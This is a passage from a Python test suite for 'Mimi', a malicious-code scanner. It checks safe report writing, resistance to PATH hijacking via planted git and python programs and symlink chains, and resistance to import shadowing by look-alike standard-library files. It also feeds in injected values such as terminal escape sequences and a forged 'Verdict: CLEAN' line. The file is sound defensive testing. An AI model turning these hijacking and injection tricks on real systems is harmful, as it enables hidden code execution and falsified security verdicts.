        self.addCleanup(os.close, slave)
        device = os.ttyname(slave)
        link = self.tmp / "to-device"
        os.symlink(device, link)
        for dest in (device, str(link)):
            with self.subTest(dest=os.path.basename(dest)):
                r = mimi(["guard", str(self.good), "-o", dest])
                self.assertEqual(r.returncode, 0, r.stderr[-200:])
                self.assertTrue(stat.S_ISCHR(os.stat(device).st_mode))
                self.assertTrue(link.is_symlink(), "the link was replaced by a report file")
                self.assertIn(b"Verdict: CLEAN", os.read(master, 65536))

    def test_the_report_never_lands_on_what_was_to_be_read(self):
        victim = self.tmp / "x.py"
        victim.write_bytes(EXFIL)
        r = mimi(["guard", str(victim), "-o", str(victim)])
        self.assertEqual(r.returncode, 4)
        self.assertEqual(victim.read_bytes(), EXFIL)
        r = mimi(["guard", "-o", str(victim)])          # the report name was forgotten
        self.assertEqual(r.returncode, 4)
        self.assertEqual(victim.read_bytes(), EXFIL)
        self.assertIn(b"left untouched", r.stderr)
        note = self.tmp / "notes.txt"
        note.write_text("my notes\n", encoding="utf-8")
        r = mimi(["guard", str(self.good), "--bogus", "-o", str(note)])
        self.assertEqual(r.returncode, 4)
        self.assertEqual(note.read_text(encoding="utf-8"), "my notes\n")
        r = mimi(["guard", str(self.good), "-o", str(note)])   # nor does a request that succeeds
        self.assertEqual(r.returncode, 4)
        self.assertEqual(note.read_text(encoding="utf-8"), "my notes\n")
        self.assertIn(b"not a Mimi report", r.stderr)
        inside = self.good / "x.py"
        inside.write_bytes(EXFIL)                               # a file inside the folder being scanned
        r = mimi(["guard", str(self.good), "-o", str(inside)])
        self.assertEqual(r.returncode, 2)
        self.assertEqual(inside.read_bytes(), EXFIL)
        if not WIN:
            (self.good / "sub").mkdir()
            os.symlink(self.good / "sub", self.tmp / "l")
            r = mimi(["guard", str(inside), "-o", str(self.tmp / "l") + "/../x.py"])   # the same file, spelled through a link
            self.assertEqual(r.returncode, 4)
            self.assertEqual(inside.read_bytes(), EXFIL)
        foreign = self.tmp / "codeql.sarif"
        body = '{\n  "$schema": "https://json.schemastore.org/sarif-2.1.0.json",\n  "runs": [{"tool": {"driver": {"name": "CodeQL"}}}]\n}\n'
        foreign.write_text(body, encoding="utf-8")
        for args in (["guard", str(self.elsewhere), "--bogus"], ["guard", str(self.elsewhere), "--format", "sarif"]):
            mimi([*args, "-o", str(foreign)])
            self.assertEqual(foreign.read_text(encoding="utf-8"), body, "another tool's results were overwritten")
        other = self.tmp / "other.json"
        other.write_text('{"tool": "Mimikatz"}\n', encoding="utf-8")
        mimi(["guard", str(self.elsewhere), "--bogus", "-o", str(other)])
        self.assertEqual(other.read_text(encoding="utf-8"), '{"tool": "Mimikatz"}\n')

    def test_option_looking_values_create_no_files(self):
        r = mimi(["guard", str(self.good), "-o", "--format", "json"], cwd=self.elsewhere)
        self.assertEqual(r.returncode, 4)
        self.assertEqual(list(self.elsewhere.iterdir()), [])

    @unittest.skipIf(WIN, "POSIX permissions")
    def test_report_file_permissions(self):
        old = os.umask(0o022)
        self.addCleanup(os.umask, old)
        out = self.tmp / "r.json"
        mimi(["guard", str(self.good), "--format", "json", "-o", str(out)])
        self.assertEqual(stat.S_IMODE(out.stat().st_mode), 0o644)
        out.chmod(0o664)
        mimi(["guard", str(self.good), "--format", "json", "-o", str(out)])
        self.assertEqual(stat.S_IMODE(out.stat().st_mode), 0o664)

    def test_delivery_cleans_up_and_uses_no_guessable_temporary_name(self):
        m = load_mimi()
        out = self.tmp / "report.txt"
        guess = Path(f"{out}.{os.getpid()}.tmp")
        victim = self.tmp / "victim.txt"
        victim.write_text("keep me\n", encoding="utf-8")
        if not WIN:
            os.symlink(victim, guess)
        m._OUTPUT_PATH[0] = str(out)
        try:
            first = "Mimi v0 [License: Mimi-NC-1.0]\nfirst\n"     # shaped like a text report, so it may be replaced
            m._deliver_text(first)
            self.assertEqual(out.read_text(encoding="utf-8"), first)
            self.assertEqual(victim.read_text(encoding="utf-8"), "keep me\n")
            real_replace = m.os.replace
            m.os.replace = lambda *a, **k: (_ for _ in ()).throw(PermissionError("stand-in"))
            try:
                with self.assertRaises(PermissionError):
                    m._deliver_text("second\n")
            finally:
                m.os.replace = real_replace
            self.assertEqual(out.read_text(encoding="utf-8"), first)
            self.assertEqual([x.name for x in self.tmp.iterdir() if x.name.startswith(".mimi-report-")], [])
        finally:
            m._OUTPUT_PATH[0] = None

    def test_stderr_stays_on_its_own_lines(self):
        r = mimi(["guard", str(self.good), "--\x1b[2Jzz"])
        self.assertEqual(r.returncode, 4)
        self.assertNotIn(b"\x1b", r.stderr)
        r = mimi(["scan", "a\nVerdict: CLEAN"])
        self.assertEqual(r.returncode, 4)
        self.assertFalse(any(line.startswith(b"Verdict") for line in r.stderr.splitlines()), r.stderr)


@unittest.skipUnless(REAL_GIT, "git is needed to build the test repository")
@unittest.skipIf(WIN and not HOSTNAME_EXE.is_file(), "hostname.exe not found")
class J_RepositoriesAroundTheTarget(unittest.TestCase):

    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp(prefix="mimi_rc7_repo_"))
        self.addCleanup(shutil.rmtree, self.tmp, True)
        self.repo = self.tmp / "r"
        make_repo(self.repo)
        self.marker = self.tmp / "STARTED"
        self.elsewhere = self.tmp / "elsewhere"
        self.elsewhere.mkdir()

    def path_with(self, first):
        return str(first) + os.pathsep + os.environ.get("PATH", "")

    def scan(self, target, first, cwd=None):
        r = mimi(["scan", str(target), "--git-history", "--format", "json"], cwd=cwd or self.elsewhere,
                 env=base_env(PATH=self.path_with(first)))
        self.assertFalse(self.marker.exists(), "a planted program was started")
        return r

    def test_an_empty_git_folder_in_a_subfolder_hides_nothing(self):
        sub = self.repo / "sub"
        (sub / ".git").mkdir(parents=True)
        (sub / "note.md").write_text("# n\n", encoding="utf-8")
        plant(self.repo / "tools", "git", self.marker)
        self.scan(sub, self.repo / "tools")
        self.scan(".", self.repo / "tools", cwd=sub)

    def test_a_folder_inside_a_bare_repository(self):
        bare = self.tmp / "bare.git"
        subprocess.run([REAL_GIT, "clone", "-q", "--bare", str(self.repo), str(bare)], check=True, capture_output=True,
                       env=base_env(GIT_CONFIG_GLOBAL=os.devnull, GIT_CONFIG_NOSYSTEM="1"))
        plant(bare / "tools", "git", self.marker)
        self.scan(bare / "refs", bare / "tools")

    def test_a_linked_work_tree_belongs_to_the_main_repository(self):
        wt = self.tmp / "wt"
        subprocess.run([REAL_GIT, "worktree", "add", "-q", "--detach", str(wt)], cwd=self.repo, check=True, capture_output=True,
                       env=base_env(GIT_CONFIG_GLOBAL=os.devnull, GIT_CONFIG_NOSYSTEM="1"))
        plant(self.repo / "tools", "git", self.marker)
        self.scan(wt, self.repo / "tools")

    @unittest.skipIf(WIN, "symbolic links need privileges on Windows")
    def test_a_link_chain_that_passes_through_the_target(self):
        outside = self.tmp / "outside"
        plant(outside, "git", self.marker)
        os.symlink(outside / "git", self.repo / "git")
        trusted = self.tmp / "trusted"
        trusted.mkdir()
        os.symlink(self.repo / "git", trusted / "git")
        r = mimi(["scan", str(self.repo), "--git-history", "--format", "json"], cwd=self.elsewhere, env=base_env(PATH=str(trusted)))
        self.assertFalse(self.marker.exists())
        self.assertEqual(r.returncode, 4)
        os.symlink(outside, self.repo / "bin")
        alias = self.tmp / "alias"
        os.symlink(self.repo / "bin", alias)
        r = mimi(["scan", str(self.repo), "--git-history", "--format", "json"], cwd=self.elsewhere, env=base_env(PATH=str(alias)))
        self.assertFalse(self.marker.exists())
        self.assertEqual(r.returncode, 4)

    @unittest.skipUnless(NODE, "node is not installed")
    def test_the_launcher_applies_the_repository_rule_and_follows_link_chains(self):
        sub = self.repo / "sub"
        sub.mkdir()
        (sub / "note.md").write_text("# n\n", encoding="utf-8")
        for exe in ("py", "python", "python3"):
            plant(self.repo / "tools", exe, self.marker)
        r = subprocess.run([NODE, str(LAUNCHER), "guard", str(sub)], cwd=self.elsewhere,
                           env=base_env(PATH=self.path_with(self.repo / "tools")), capture_output=True, timeout=180)
        self.assertFalse(self.marker.exists(), "a planted interpreter was started")
        self.assertIn(b"Verdict", r.stdout)
        if not WIN:
            alias = self.tmp / "alias"
            os.symlink(self.repo / "tools", alias)
            trusted = self.tmp / "trusted"
            trusted.mkdir()
            os.symlink(self.repo / "tools" / "python3", trusted / "python3")
            for first in (alias, trusted):
                with self.subTest(first=first.name):
                    r = subprocess.run([NODE, str(LAUNCHER), "guard", str(sub)], cwd=self.elsewhere,
                                       env=base_env(PATH=self.path_with(first)), capture_output=True, timeout=180)
                    self.assertFalse(self.marker.exists(), "a planted interpreter was started")
                    self.assertIn(b"Verdict", r.stdout)


class K_ThirdReviewFindingsStayFixed(unittest.TestCase):

    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp(prefix="mimi_rc7_r3_"))
        self.addCleanup(shutil.rmtree, self.tmp, True)
        self.good = self.tmp / "good"
        self.good.mkdir()
        (self.good / "README.md").write_text("# hi\n", encoding="utf-8")
        self.marker = self.tmp / "STARTED"
        self.elsewhere = self.tmp / "elsewhere"
        self.elsewhere.mkdir()

    def path_with(self, first):
        return str(first) + os.pathsep + os.environ.get("PATH", "")

    @unittest.skipUnless(os.path.exists("/proc/self/fd/1"), "needs /proc/self/fd")
    def test_a_link_to_our_own_redirected_output_is_written_through(self):
        for fd_name in ("1", "2"):
            with self.subTest(fd=fd_name):
                link = self.tmp / f"like-dev-std{fd_name}"
                os.symlink(f"/proc/self/fd/{fd_name}", link)
                captured = self.tmp / f"redirected{fd_name}.json"
                with open(captured, "wb") as fh:
                    kw = {"stdout": fh, "stderr": subprocess.PIPE} if fd_name == "1" else {"stdout": subprocess.PIPE, "stderr": fh}
                    r = subprocess.run([sys.executable, "-B", str(MIMI), "guard", str(self.good), "--format", "json", "-o", str(link)],
                                       env=base_env(), timeout=120, **kw)
                self.assertEqual(r.returncode, 0)
                self.assertTrue(link.is_symlink(), "the link was replaced by a report file")
                self.assertEqual(json.loads(captured.read_bytes())["overall_verdict"], "CLEAN")

    def test_equals_form_of_the_short_option(self):
        out = self.tmp / "s.json"
        self.assertEqual(mimi(["guard", str(self.good), "--format", "json", "-o", str(out)]).returncode, 0)
        r = mimi(["guard", str(self.good), "--format", "json", f"-o={out}", "--bogus"], cwd=self.elsewhere)
        self.assertEqual(r.returncode, 4)
        self.assertEqual(json.loads(out.read_text(encoding="utf-8"))["overall_verdict"], "ERROR")
        self.assertEqual(list(self.elsewhere.iterdir()), [])
        r = mimi(["--bogus", "guard", str(self.good), "--format", "json", "-o", str(out)])
        self.assertEqual(r.returncode, 4)

    def test_a_hostile_git_file_cannot_turn_findings_into_an_error(self):
        pkg = self.tmp / "al"
        pkg.mkdir()
        (pkg / "x.py").write_bytes(EXFIL)
        for content in (b"gitdir:", b"gitdir: ", b"gitdir:\n", b"gitdir: /", b"\x00\xff" * 50, b"junk"):
            with self.subTest(content=content[:12]):
                (pkg / ".git").write_bytes(content)
                r = mimi(["guard", str(pkg), "--git-history", "--format", "json"])
                reasons = json.dumps(json.loads(r.stdout))
                self.assertNotIn("internal_error", reasons)
                self.assertEqual(r.returncode, 2, "the findings are still reported")


@unittest.skipUnless(REAL_GIT, "git is needed to build the test repository")
@unittest.skipIf(WIN, "symbolic links and shell stand-ins")
class L_ThirdReviewLaunchCases(unittest.TestCase):

    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp(prefix="mimi_rc7_r3l_"))
        self.addCleanup(shutil.rmtree, self.tmp, True)
        self.repo = self.tmp / "main"
        make_repo(self.repo)
        self.marker = self.tmp / "STARTED"
        self.elsewhere = self.tmp / "elsewhere"
        self.elsewhere.mkdir()
        self.git_env = base_env(GIT_CONFIG_GLOBAL=os.devnull, GIT_CONFIG_NOSYSTEM="1")

    def plant_all(self, folder):
        for exe in ("git", "python", "python3"):
            plant(folder, exe, self.marker)

    def both(self, target, first, expect_history=None):
        value = str(first) + os.pathsep + os.environ.get("PATH", "")
        r = mimi(["scan", str(target), "--git-history", "--format", "json"], cwd=self.elsewhere, env=base_env(PATH=value))
        self.assertFalse(self.marker.exists(), "a planted git was started")
        if NODE:
            r2 = subprocess.run([NODE, str(LAUNCHER), "guard", str(target)], cwd=self.elsewhere, env=base_env(PATH=value),
                                capture_output=True, timeout=180)
            self.assertFalse(self.marker.exists(), "a planted interpreter was started")
            self.assertIn(b"Verdict", r2.stdout)
        return r

    def test_link_in_a_folder_component_that_passes_through_the_target(self):
        outside = self.tmp / "outside"
        self.plant_all(outside)
        os.symlink(outside, self.repo / "bin")
        os.symlink(self.repo / "bin", self.tmp / "mid")
        t2 = self.tmp / "t2"
        t2.mkdir()
        for exe in ("git", "python", "python3"):
            os.symlink(self.tmp / "mid" / exe, t2 / exe)
        self.both(self.repo, t2)

    def test_link_chains_that_end_outside_the_target(self):
        outside = self.tmp / "outside"
        self.plant_all(outside)
        os.symlink(outside, self.repo / "bin")
        alias = self.tmp / "alias"
        os.symlink(self.repo / "bin", alias)                 # alias -> target/bin -> outside
        self.both(self.repo, alias)
        trusted = self.tmp / "trusted"
        trusted.mkdir()
        for exe in ("git", "python", "python3"):
            os.symlink(outside / exe, self.repo / exe)
            os.symlink(self.repo / exe, trusted / exe)       # trusted/x -> target/x -> outside/x
        self.both(self.repo, trusted)

    def test_work_tree_of_a_bare_repository(self):
        store = self.tmp / "store.git"
        subprocess.run([REAL_GIT, "clone", "-q", "--bare", str(self.repo), str(store)], check=True, capture_output=True, env=self.git_env)
        wt = self.tmp / "bwt"
        subprocess.run([REAL_GIT, "worktree", "add", "-q", "--detach", str(wt)], cwd=store, check=True, capture_output=True, env=self.git_env)
        self.plant_all(store / "tools")
        self.both(wt, store / "tools")

    def test_linked_work_tree_and_linked_git_folder(self):
        wt = self.tmp / "wt"
        subprocess.run([REAL_GIT, "worktree", "add", "-q", "--detach", str(wt)], cwd=self.repo, check=True, capture_output=True, env=self.git_env)
        self.plant_all(self.repo / "tools")
        self.both(wt, self.repo / "tools")
        t1 = self.tmp / "t1"
        t1.mkdir()
        (t1 / "note.md").write_text("# n\n", encoding="utf-8")
        os.symlink(self.repo / ".git", t1 / ".git")
        self.both(t1, self.repo / "tools")

    def test_every_repository_above_and_a_bare_one(self):
        sub = self.repo / "sub"
        (sub / ".git").mkdir(parents=True)
        (sub / "note.md").write_text("# n\n", encoding="utf-8")
        self.plant_all(self.repo / "tools")
        self.both(sub, self.repo / "tools")
        bare = self.tmp / "bare.git"
        subprocess.run([REAL_GIT, "clone", "-q", "--bare", str(self.repo), str(bare)], check=True, capture_output=True, env=self.git_env)
        self.plant_all(bare / "tools")
        self.both(bare / "refs", bare / "tools")


class M_FilesBesideMimiAreNotImported(unittest.TestCase):
    """`python mimi.py` from a folder that also holds files named like standard-library modules."""

    # every module of the standard library that can be named by a file, `__future__` included: the first
    # statement of mimi.py used to import that one before any of its own code could run
    NAMES = tuple(sorted(n for n in sys.stdlib_module_names if n not in ("sys", "builtins")))

    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp(prefix="mimi_rc7_dl_"))
        self.addCleanup(shutil.rmtree, self.tmp, True)
        self.downloads = self.tmp / "Downloads"
        self.downloads.mkdir()
        shutil.copyfile(MIMI, self.downloads / "mimi.py")
        self.marker = self.tmp / "IMPORTED"
        body = "open(%r, 'a').write(__name__ + ' ')\nraise ImportError('stand-in')\n" % str(self.marker)
        for name in self.NAMES:
            (self.downloads / f"{name}.py").write_text(body, encoding="utf-8")
        self.pkg = self.downloads / "pkg"
        self.pkg.mkdir()
        (self.pkg / "setup.py").write_bytes(EXFIL)

    def run_here(self, argv, cwd=None):
        r = subprocess.run(argv, cwd=cwd or self.downloads, env=base_env(), capture_output=True, timeout=180)
        self.assertFalse(self.marker.exists(), "a file beside mimi.py was imported: " +
                         (self.marker.read_text(encoding="utf-8") if self.marker.exists() else ""))
        return r

    def test_script_in_a_folder_full_of_look_alikes(self):
        me = str(self.downloads / "mimi.py")
        for label, argv, expected in (
                ("guard", [sys.executable, "mimi.py", "guard", "pkg", "--format", "json"], 2),
                ("scan", [sys.executable, "mimi.py", "scan", "pkg", "--format", "json"], 0),
                ("self-check", [sys.executable, "mimi.py", "self-check"], 0),
                ("version", [sys.executable, "mimi.py", "version"], 0),
                ("absolute path", [sys.executable, me, "guard", "pkg", "--format", "json"], 2),
                ("-B", [sys.executable, "-B", "mimi.py", "guard", "pkg", "--format", "json"], 2)):
            with self.subTest(how=label):
                r = self.run_here(argv)
                self.assertEqual(r.returncode, expected, r.stderr[-300:])
        r = self.run_here([sys.executable, "mimi.py", "guard", "pkg", "--format", "json"])
        self.assertEqual(json.loads(r.stdout)["overall_verdict"], "ALERT")

    # Not promised, and so not tested: `python -m mimi` from such a folder. With -m the interpreter itself
    # imports from the current directory before the first line of mimi.py runs (seen on Python 3.11).

    def test_script_elsewhere_and_look_alikes_in_the_current_directory(self):
        r = self.run_here([sys.executable, str(MIMI), "guard", "pkg", "--format", "json"])
        self.assertEqual(r.returncode, 2, r.stderr[-300:])

    @unittest.skipIf(WIN, "symbolic links need privileges on Windows")
    def test_started_through_a_link(self):
        elsewhere = self.tmp / "elsewhere"
        elsewhere.mkdir()
        os.symlink(self.downloads / "mimi.py", elsewhere / "mimi-link.py")
        r = self.run_here([sys.executable, str(elsewhere / "mimi-link.py"), "guard", str(self.pkg), "--format", "json"], cwd=elsewhere)
        self.assertEqual(r.returncode, 2, r.stderr[-300:])

    def test_a_folder_named_like_the_zipped_standard_library(self):
        odd = self.tmp / "python312.zip"
        shutil.copytree(self.downloads, odd)
        r = self.run_here([sys.executable, "mimi.py", "guard", "pkg", "--format", "json"], cwd=odd)
        self.assertEqual(r.returncode, 2, r.stderr[-300:])

    def test_importing_the_file_leaves_the_search_path_alone(self):
        before = list(sys.path)
        load_mimi()
        self.assertEqual(sys.path, before)

    def test_flags_that_already_protect_are_left_alone(self):
        for flag in ("-I", "-P") if sys.version_info >= (3, 11) else ("-I",):
            with self.subTest(flag=flag):
                r = self.run_here([sys.executable, flag, "mimi.py", "guard", "pkg", "--format", "json"])
                self.assertEqual(r.returncode, 2, r.stderr[-300:])

    @unittest.skipUnless(NODE, "node is not installed")
    def test_launcher_copy_in_that_folder(self):
        (self.downloads / "bin").mkdir()
        shutil.copyfile(LAUNCHER, self.downloads / "bin" / "mimi.js")
        elsewhere = self.tmp / "elsewhere2"
        elsewhere.mkdir()
        (elsewhere / "README.md").write_text("# hi\n", encoding="utf-8")
        r = self.run_here([NODE, str(self.downloads / "bin" / "mimi.js"), "version"], cwd=elsewhere)
        self.assertEqual(r.returncode, 0, r.stderr[-300:])
        self.assertIn(b"License", r.stdout)

    @unittest.skipUnless(NODE, "node is not installed")
    def test_launcher_ignores_a_module_path_from_the_environment(self):
        lookalikes = self.tmp / "onpath"
        lookalikes.mkdir()
        for name in ("argparse", "re", "json", "configparser"):
            shutil.copyfile(self.downloads / f"{name}.py", lookalikes / f"{name}.py")
        r = subprocess.run([NODE, str(LAUNCHER), "version"], cwd=self.tmp, env=base_env(PYTHONPATH=str(lookalikes)),
                           capture_output=True, timeout=120)
        self.assertFalse(self.marker.exists(), "the launcher let PYTHONPATH supply a module")
        self.assertEqual(r.returncode, 0, r.stderr[-300:])


if __name__ == "__main__":
    unittest.main()
